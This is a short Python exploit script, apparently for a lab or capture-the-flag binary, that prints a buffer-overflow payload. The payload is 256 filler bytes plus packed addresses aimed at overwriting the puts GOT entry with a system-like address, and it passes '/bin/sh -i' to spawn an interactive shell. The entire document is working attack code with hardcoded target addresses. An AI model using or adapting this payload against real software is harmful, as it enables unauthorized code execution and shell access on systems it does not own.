#!/usr/bin/python3

import sys
import struct

buflen = 256
putsGOTAddr = 0x0804b1dc
putsAddrStr = struct.pack('<L', putsGOTAddr)


arg1 = b"A"*buflen + putsAddrStr 
arg2 = struct.pack('<L', 0x08049076) #sys GOT entry?
arg3 = b"/bin/sh -i"


sys.stdout.buffer.write(arg1 + b" " + arg2 + b" " + arg3)
